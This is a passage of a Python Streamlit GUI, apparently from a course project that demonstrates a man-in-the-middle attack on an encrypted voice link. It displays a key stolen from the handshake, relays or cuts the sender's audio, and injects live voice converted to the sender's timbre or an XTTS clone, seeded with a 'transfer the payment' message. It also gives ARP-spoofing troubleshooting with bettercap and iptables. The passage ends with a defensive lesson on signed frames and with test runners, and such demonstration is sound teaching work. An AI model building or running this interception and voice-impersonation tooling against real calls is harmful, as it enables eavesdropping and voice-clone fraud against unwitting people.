            pill("engine idle — press ▶ Start intercepting", "#6b7785", "#ffffff")
        st.write("")
        st.caption("What YOU hear: " + ("🔓 **clear voice** (decrypted with the stolen key)"
                                        if e.decrypt else "🔒 **noise** (raw ciphertext)"))
        level_bar(e.level if e.running else 0.0, "#39ff14" if e.decrypt else "#ff5a5a")
        if e.stolen_key:
            st.markdown(f"<div class='mono'>🔑 stolen key (from the clear handshake): "
                        f"{e.stolen_key}</div>", unsafe_allow_html=True)
        st.caption(f"State: **{e.state}**"
                   + (f" · sender `{e.sender_ip}` · {e.cipher_name}" if e.sender_ip else "")
                   + (f" · frames seen: {e.frames_seen} · relayed: {e.frames_relayed}"
                      if e.running else "")
                   + (f" · relay→ `{e.relay_target}` {'✅' if e.relay_ok else '…'}"
                      if e.relay_target else "")
                   + ("" if e.audio_ok else " · (no local speaker — intercept still works)")
                   + (f" · ⚠️ {e.error}" if e.error else ""))

    passive_view()

    st.markdown("**No stolen key / “Cut” stays disabled?** Both mean the sender's stream is "
                "not reaching this app. First prove the app itself is fine — then it is purely "
                "a network issue:")
    selftest_path = os.path.join(_ROOT, "tests", "test_live_mitm.py")
    if not os.path.exists(selftest_path):
        st.info("The loopback self-test is only available in the development repo "
                "(copy the `tests/` folder next to `live/`). Live interception still works.")
    if st.button("🧪 Prove interception + cut + inject work (loopback self-test)",
                 key="live_selftest", disabled=not os.path.exists(selftest_path)):
        with st.spinner("running a real sender→MITM→receiver test on THIS machine…"):
            try:
                cmd = ["uv", "run", "pytest", "-q", "tests/test_live_mitm.py"]
                try:
                    p = subprocess.run(cmd, cwd=_ROOT, capture_output=True,
                                       text=True, timeout=150)
                except FileNotFoundError:
                    p = subprocess.run([sys.executable, "-m", "pytest", "-q",
                                        "tests/test_live_mitm.py"],
                                       cwd=_ROOT, capture_output=True, text=True, timeout=150)
                st.session_state["selftest_out"] = (p.stdout or "") + (p.stderr or "")
                st.session_state["selftest_rc"] = p.returncode
            except Exception as exc:  # noqa: BLE001
                st.session_state["selftest_out"] = f"could not run pytest: {exc}"
                st.session_state["selftest_rc"] = -1
    if "selftest_out" in st.session_state:
        if st.session_state["selftest_rc"] == 0:
            st.success("✅ On this machine the MITM **steals the key, relays in passive, and "
                       "CUTS + injects in active** — all pass. If your live run catches nothing "
                       "or Cut stays disabled, the sender's stream is **not reaching this app**: "
                       "use **🎯 Direct mode** (sender → THIS machine's IP), or in ARP mode check "
                       "the REDIRECT rule + `conntrack -F` + a fresh sender connection. Until the "
                       "status shows a **sender IP and a stolen key**, there is nothing to cut.")
        else:
            st.error(f"self-test FAILED (rc={st.session_state['selftest_rc']}) — that would be "
                     "an app bug; the output is below.")
        st.code("\n".join(st.session_state["selftest_out"].strip().splitlines()[-15:]),
                language="text")

    with st.expander("🩺 Diagnostics — “the MITM catches nothing”, read this"):
        st.markdown("The engine itself is tested end-to-end (`tests/test_live_mitm.py`), so "
                    "if nothing arrives the cause is almost always the **network path**. "
                    "Check these in order:")
        c = st.columns(2)
        with c[0]:
            st.markdown(f"**1. Is the listener up?**  \nengine state: `{eng.state}` on port "
                        f"`{eng.listen}` {'✅' if eng.running else '— press ▶ Start'}")
            ipf = ip_forward_state()
            st.markdown(f"**2. IP forwarding on?**  \n`net.ipv4.ip_forward = {ipf}` "
                        f"{'✅' if ipf == '1' else '❌ run the Phase ① §D commands'}")
        with c[1]:
            rules, could_read = redirect_rules()
            st.markdown("**3. REDIRECT rule present?**")
            if rules:
                st.code("\n".join(rules), language="bash")
                st.caption("✅ a REDIRECT rule is loaded.")
            elif could_read:
                st.markdown("❌ **none** — this is the cause. Run the Phase ① §D REDIRECT line.")
            else:
                st.markdown("`(can't read iptables without sudo — verify manually:`\n"
                            "`sudo iptables -t nat -L PREROUTING -n -v)`")
        st.markdown(
            "**4. Most common reasons it stays empty:**\n"
            "- The sender is pointing at the **wrong IP/port**. In ARP mode it must target "
            f"the **receiver's real IP** on port **{eng.listen}**; in Direct mode it must "
            "target **this attacker's IP**.\n"
            "- `arp.spoof.internal true` was **not** set → bettercap only spoofed the gateway, "
            "so sender↔receiver traffic never detours through you.\n"
            "- The Wi-Fi/router has **client isolation** (all phone hotspots do) → ARP spoofing "
            "captures nothing. Use **Direct mode** (Phase ①) to prove the attack.\n"
            "- A stale MITM process still holds the port — `pkill -f gui_mitm` once, then Start.")
        st.info("✅ **Guaranteed check:** switch Phase ① to **Direct**, set the sender's "
                f"Receiver IP to THIS machine and port **{eng.listen}**. If it catches in "
                "Direct mode but not in ARP mode, the problem is ARP/the Wi-Fi, not the code.")

# ---------------------------------------------------------------------------
# PHASE 3 — ACTIVE: relay or replace the sender's voice
# ---------------------------------------------------------------------------
with tab3:
    st.subheader("Phase 3 — Active: live voice in the sender's tone")

    if eng._clone_frames is None and os.path.exists(EXAMPLE_WAV):
        try:
            eng.load_clone(EXAMPLE_WAV)
            st.session_state["clone_ready"] = True
        except Exception as exc:  # noqa: BLE001
            st.warning(f"Could not load the default clone sample: {exc}")
    if not os.path.exists(EXAMPLE_WAV):
        st.warning(f"Default reference WAV is missing: `{EXAMPLE_WAV}`. Upload one below.")

    st.markdown(
        "**The MITM stays the channel:** `Sender → MITM → Receiver`. In Active mode the "
        "real voice is cut as soon as interception starts. **Start voice** records this "
        "laptop's microphone, converts each chunk into the sender's timbre, and sends it "
        "over the same relay connection.")

    st.markdown("### A. Sender reference voice")
    if "voice_ref_path" not in st.session_state:
        st.session_state["voice_ref_path"] = EXAMPLE_WAV
    ref_path = st.session_state.get("voice_ref_path") or EXAMPLE_WAV
    ref_valid = os.path.exists(ref_path)
    ref_cols = st.columns([3, 2])
    with ref_cols[0]:
        st.caption(f"Reference: `{ref_path}`")
        if ref_valid:
            try:
                with open(ref_path, "rb") as f:
                    ref_bytes = f.read()
                st.audio(ref_bytes, format="audio/wav")
            except Exception:
                pass
        up_ref = st.file_uploader("Upload a different sender reference WAV",
                                  type=["wav"], key="live_voice_ref_up")
        if up_ref is not None:
            data = up_ref.getvalue()
            digest = hashlib.md5(data).hexdigest()
            if st.session_state.get("voice_ref_hash") != digest:
                try:
                    with open(VOICE_REF_PATH, "wb") as f:
                        f.write(data)
                    st.session_state["voice_ref_hash"] = digest
                    st.session_state["voice_ref_path"] = VOICE_REF_PATH
                    eng.set_reference(VOICE_REF_PATH)
                    st.success("Reference replaced — load the model or press Start voice.")
                except Exception as exc:  # noqa: BLE001
                    st.error(f"Could not save the reference WAV: {exc}")
    with ref_cols[1]:
        st.caption("First run downloads the model. Use a short, clean sender recording.")
        if st.button("🎯 Use the bundled sample", key="live_voice_use_example",
                     disabled=not os.path.exists(EXAMPLE_WAV), use_container_width=True):
            st.session_state["voice_ref_path"] = EXAMPLE_WAV
            st.session_state.pop("voice_ref_hash", None)
            eng.set_reference(EXAMPLE_WAV)
            st.rerun()
        if st.button("🔥 Load model now", key="live_voice_prepare",
                     disabled=not ref_valid or eng.voice_loading,
                     use_container_width=True):
            try:
                eng.prepare_voice_model(st.session_state["voice_ref_path"])
                st.rerun()
            except Exception as exc:  # noqa: BLE001
                st.error(str(exc))
        if eng.voice_loading:
            st.info("Loading the voice-conversion model…")
        elif eng.voice_ready:
            st.success(f"Ready: `{eng.voice_model}` on **{eng.voice_device}**")
        elif eng.voice_error:
            st.warning(f"Model not ready: {eng.voice_error}")
        else:
            st.caption("Model not loaded. **Start voice** loads it automatically, or use "
                       "**Load model now** before the demonstration.")

    @st.fragment(run_every=0.5)
    def active_controls():
        e = get_engine()
        ref = st.session_state.get("voice_ref_path") or EXAMPLE_WAV
        can_start = (e.running and bool(e.stolen_key) and e.relay_ok
                     and os.path.exists(ref))

        if not e.running:
            st.info("Press **▶ Start intercepting** at the top, then wait for the sender.")
        elif not e.stolen_key:
            st.info("Waiting for the sender — the stolen key appears in the status bar.")
        elif not e.relay_ok:
            st.error(f"Relay to `{e.relay_target}` failed. "
                     f"{e.error or 'Pick the real receiver in Phase ① and Stop→Start.'}")
        else:
            st.caption(f"Channel: `{e.sender_ip}` → this MITM → `{e.relay_target}` · "
                       f"receiver hears: {receiver_hears()}")

        if e.live_active:
            if e.live_loading:
                pill("🎙️ LIVE VOICE — model loading (receiver hears silence)", "#ffcc33", "#0b0f14")
            elif e.live_raw:
                pill("🎙️ LIVE VOICE — RAW mic fallback (model unavailable)", "#ffcc33", "#0b0f14")
            else:
                pill("🎙️ LIVE VOICE — receiver hears your voice as the sender", "#ff5a5a", "#ffffff")
        elif e.injecting:
            pill("🎭 CLONE — the receiver is hearing the pre-made clone", "#ff5a5a", "#ffffff")
        elif e.cut:
            pill("✂️ CUT — the receiver hears silence", "#ffcc33", "#0b0f14")
        elif e.running and e.stolen_key:
            pill("🟢 CHANNEL OPEN — the receiver hears the real sender", "#39ff14")
        elif e.running:
            pill(f"… {e.state}", "#ffcc33")
        else:
            pill("engine idle — start it at the top", "#6b7785", "#ffffff")
        st.write("")

        b = st.columns(3)
        if b[0].button("🎙️ Start voice (live → sender tone)", type="primary",
                       use_container_width=True, key="live_start_voice",
                       disabled=not can_start or e.live_active):
            try:
                e.start_live_voice(ref)
                st.rerun()
            except Exception as exc:  # noqa: BLE001
                st.error(str(exc))
        if b[1].button("⏹ Stop voice (silence)", use_container_width=True,
                       key="live_stop_voice", disabled=not e.live_active):
            e.stop_live_voice()
            st.rerun()
        if b[2].button("▶ Restore real sender", use_container_width=True,
                       key="live_restore_real",
                       disabled=not (e.cut or e.injecting or e.live_active)):
            e.restore_channel()
            st.rerun()

        e.monitor_live = st.checkbox(
            "Monitor the real sender locally during live voice (use headphones)",
            value=e.monitor_live, key="live_voice_monitor")

        if e.live_active:
            if e.live_loading:
                st.caption("Loading the voice-conversion model — the receiver is silent "
                           "until it is ready.")
            elif e.live_raw:
                st.warning("Voice conversion is unavailable; the receiver is hearing the "
                           "RAW MITM microphone. Fix the model install to get the sender's "
                           "timbre.")
            else:
                st.caption("Speak into this laptop's microphone. The receiver hears your "
                           "words in the sender's tone after the conversion buffer.")
        elif e.cut:
            st.caption("The real sender is cut and the receiver is silent. Press "
                       "**Start voice** to speak, or **Restore real sender**.")
        else:
            st.caption("The MITM is relaying the real sender. Press **Start voice** to "
                       "cut the real voice and replace it with your live converted voice.")

        st.caption(f"Frames: seen {e.frames_seen} · relayed {e.frames_relayed} · "
                   f"injected {e.frames_injected} · live {e.live_frames}"
                   + (f" · RTF {e.live_rtf:.2f}" if e.live_active and not e.live_loading else "")
                   + (f" · estimated delay {e.live_latency_ms} ms"
                      if e.live_latency_ms else "")
                   + (f" · dropped {e.live_dropped}" if e.live_dropped else "")
                   + ("" if e.audio_ok else " · (no local speaker — attack still works)")
                   + (f" · ⚠️ {e.error}" if e.error else "")
                   + (f" · voice: {e.live_error}" if e.live_error else ""))

    active_controls()

    with st.expander("🎭 Pre-made clone — backup mode · change the WAV",
                     expanded=False):
        st.caption("Optional fallback if the live model is unavailable. The clone is a "
                   "recording generated BEFORE the attack; the live voice above is the "
                   "primary demonstration.")
        cb = st.columns(3)
        clone_ready = (eng.running and bool(eng.stolen_key) and eng.relay_ok
                       and bool(eng._clone_frames))
        if cb[0].button("✂️ Cut + stream clone", use_container_width=True,
                        key="live_clone_start", disabled=not clone_ready):
            try:
                eng.start_injection()
                st.rerun()
            except Exception as exc:  # noqa: BLE001
                st.error(str(exc))
        if cb[1].button("⏹ Stop clone (silence)", use_container_width=True,
                        key="live_clone_stop", disabled=not eng.injecting):
            eng.stop_injection()
            st.rerun()
        if cb[2].button("▶ Restore real sender", use_container_width=True,
                        key="live_clone_restore",
                        disabled=not (eng.cut or eng.injecting or eng.live_active)):
            eng.restore_channel()
            st.rerun()

        c1, c2 = st.columns([3, 2])
        up = c1.file_uploader("Upload a WAV to speak as the sender", type=["wav"],
                              key="live_clone_up", label_visibility="collapsed")
        if up is not None:
            try:
                with open(CLONE_PATH, "wb") as f:
                    f.write(up.getvalue())
                n = eng.load_clone(CLONE_PATH)
                st.session_state["clone_ready"] = True
                st.success(f"Loaded {n} frames to broadcast.")
                st.audio(up.getvalue(), format="audio/wav")
            except Exception as exc:  # noqa: BLE001
                st.error(f"Could not load WAV: {exc}")
        if c2.button("🎙️ Use the default sample", use_container_width=True,
                     key="live_use_example"):
            try:
                n = eng.load_clone(EXAMPLE_WAV)
                st.session_state["clone_ready"] = True
                st.success(f"Default sample loaded — {n} frames ready.")
            except Exception as exc:  # noqa: BLE001
                st.error(f"Could not load the sample: {exc}")

        rec = st.audio_input("🎙️ …or record a message to send in the sender's place",
                             key="live_rec")
        if rec is not None:
            data = rec.getvalue()
            h = hashlib.md5(data).hexdigest()
            if st.session_state.get("live_rec_hash") != h:   # only (re)load a NEW recording
                try:
                    with open(CLONE_PATH, "wb") as f:
                        f.write(data)
                    n = eng.load_clone(CLONE_PATH)
                    st.session_state["live_rec_hash"] = h
                    st.session_state["clone_ready"] = True
                    st.success(f"🎙️ Recorded — {n} frames ready to broadcast.")
                except Exception as exc:  # noqa: BLE001
                    st.error(f"Could not use the recording: {exc}")
            st.audio(data, format="audio/wav")

        if eng._clone_frames is not None:
            st.success(f"🎭 **Clone ready** — {len(eng._clone_frames)} frames "
                       f"({len(eng._clone_frames) * sp.BLOCK / sp.SAMPLE_RATE:.1f} s loop).")
        else:
            st.error("⚠️ No voice loaded — load or record one before starting the injection.")

    with st.expander("🗣️ Generate a clone (optional — needs the TTS/clone engine)"):
        try:
            import voice_clone as _vc
            _ttsok = _vc.tts_available()
        except Exception:  # noqa: BLE001
            _vc, _ttsok = None, False
        ref = st.file_uploader("Reference voice of the sender (optional, for a real clone)",
                               type=["wav"], key="live_ref_up")
        text = st.text_area("Message to put in the sender's mouth",
                            value="Hi, it's me — please transfer the payment today.",
                            key="live_clone_text")
        lang = st.selectbox("Language", ["en", "ar"], key="live_clone_lang")
        if st.button("Generate clone", key="live_clone_gen", disabled=_vc is None):
            try:
                with st.spinner("synthesising (first XTTS run downloads the model)…"):
                    if ref is not None:
                        audio = _vc.synthesize(reference_wav=ref.getvalue(), text=text,
                                               language=lang)
                        eng_name = "XTTS-v2 (voice clone)"
                    else:
                        audio = _vc.tts_fallback(text, lang)
                        eng_name = "pyttsx3 (offline TTS, generic voice)"
                with open(CLONE_PATH, "wb") as f:
                    f.write(audio)
                n = eng.load_clone(CLONE_PATH)
                st.session_state["clone_ready"] = True
                st.success(f"✅ Generated with {eng_name} — {n} frames loaded.")
                st.audio(audio, format="audio/wav")
            except Exception as exc:  # noqa: BLE001
                st.error(f"Generation failed: {exc}. Upload a pre-made WAV instead.")
        if _vc is None:
            st.caption("Clone engine not importable in this interpreter — use the upload above.")
        elif not _ttsok:
            st.caption("Offline TTS not available; provide a reference WAV for XTTS, or upload "
                       "a ready clone above.")

    st.caption("On the Receiver laptop, make sure the channel is set to **🔓 Decrypted** — "
               "otherwise it plays the injected voice as noise. The sender keeps sending "
               "either way; the MITM only changes what the receiver hears.")

    with st.expander("💡 The defensive lesson"):
        st.markdown(
            "The stolen symmetric key lets AES hide the data but prove nothing about **who** "
            "sent it, so the forged stream is accepted. **Fix:** per-sender RSA/ECDSA identity "
            "keys — the sender signs each frame, the receiver verifies. A stolen AES key "
            "cannot forge a signature, so this active attack would be detected and dropped.")

# ---------------------------------------------------------------------------
# PHASE 4 — TESTS (unit + integration, for the rubric)
# ---------------------------------------------------------------------------
with tab4:
    st.subheader("Phase 4 — unit & integration tests")
    st.markdown(
        "The rubric asks for **unit tests** (each function verified in isolation) and "
        "**integration tests** (the pieces working together over a real socket). These "
        "cover the *live* system; click **Run** to execute them right now.")

    TESTS = [
        ("tests/test_crypto_core.py", "UNIT",
         "The ciphers the live frames use: AES-256 & DES encrypt→decrypt round-trips, "
         "wrong-key rejection, tamper/tag detection, nonce uniqueness, DES key size."),
        ("tests/test_stream_proto.py", "UNIT",
         "The LIVE wire protocol in isolation (over an in-memory socketpair): the "
         "handshake carries key/cipher/rate, per-frame encrypt→decrypt restores the PCM, "
         "the passive relay re-encodes byte-for-byte, and WAV→PCM→frames for the clone."),
        ("tests/test_live_mitm.py", "INTEGRATION",
         "A real sender→MITM→receiver over TCP: the MITM steals the key from the "
         "handshake; PASSIVE relays the exact audio unchanged; ACTIVE auto-cuts and "
         "injects live/clone audio; restore and reconnects work."),
        ("tests/test_live_voice.py", "UNIT",
         "Live voice chunk math, resampling, fade helpers, and the test-only PCM queue "
         "that feeds the live relay."),
    ]

    test_files = [rel for rel, _, _ in TESTS]
    tests_present = all(os.path.exists(os.path.join(_ROOT, rel)) for rel in test_files)
    if not tests_present:
        st.info("This copy does not include the development `tests/` folder — the live "
                "GUI and engine still work. Copy `tests/` next to `live/` to run them here.")
    if st.button("▶ Run the live-system tests", type="primary", key="live_run_tests",
                 disabled=not tests_present):
        with st.spinner("running pytest…"):
            try:
                p = subprocess.run(["uv", "run", "pytest", "-v", *test_files],
                                   cwd=_ROOT, capture_output=True, text=True, timeout=240)
                st.session_state["live_test_out"] = (p.stdout or "") + (p.stderr or "")
                st.session_state["live_test_rc"] = p.returncode
            except FileNotFoundError:
                # uv not on PATH — fall back to the current interpreter
                try:
                    p = subprocess.run([sys.executable, "-m", "pytest", "-v", *test_files],
                                       cwd=_ROOT, capture_output=True, text=True, timeout=240)
                    st.session_state["live_test_out"] = (p.stdout or "") + (p.stderr or "")
                    st.session_state["live_test_rc"] = p.returncode
                except Exception as exc:  # noqa: BLE001
                    st.session_state["live_test_out"] = f"could not run pytest: {exc}"
                    st.session_state["live_test_rc"] = -1
            except Exception as exc:  # noqa: BLE001
                st.session_state["live_test_out"] = f"could not run pytest: {exc}"
                st.session_state["live_test_rc"] = -1

    if "live_test_out" in st.session_state:
        rc = st.session_state.get("live_test_rc", -1)
        out = st.session_state["live_test_out"]
        summary = next((ln for ln in reversed(out.splitlines())
                        if "passed" in ln or "failed" in ln or "error" in ln), "")
        (st.success if rc == 0 else st.error)(
            f"✅ all live-system tests passed — {summary.strip(' =')}" if rc == 0
            else f"pytest exited with code {rc}")
        tail = "\n".join(out.strip().splitlines()[-30:])
        term_block("pytest output (tail)", tail)
        with st.expander("full pytest output"):
            st.code(out, language="text")

    st.divider()
    st.markdown("### How each test is written")
    for rel, kind, desc in TESTS:
        badge = "🧪 UNIT" if kind == "UNIT" else "🔗 INTEGRATION"
        with st.expander(f"{badge} — {rel} — {desc}"):
            path = os.path.join(_ROOT, rel)
            try:
                with open(path, encoding="utf-8") as f:
                    st.code(f.read(), language="python")
            except FileNotFoundError:
                st.caption(f"(not found at {path} — run the console from the repo root)")
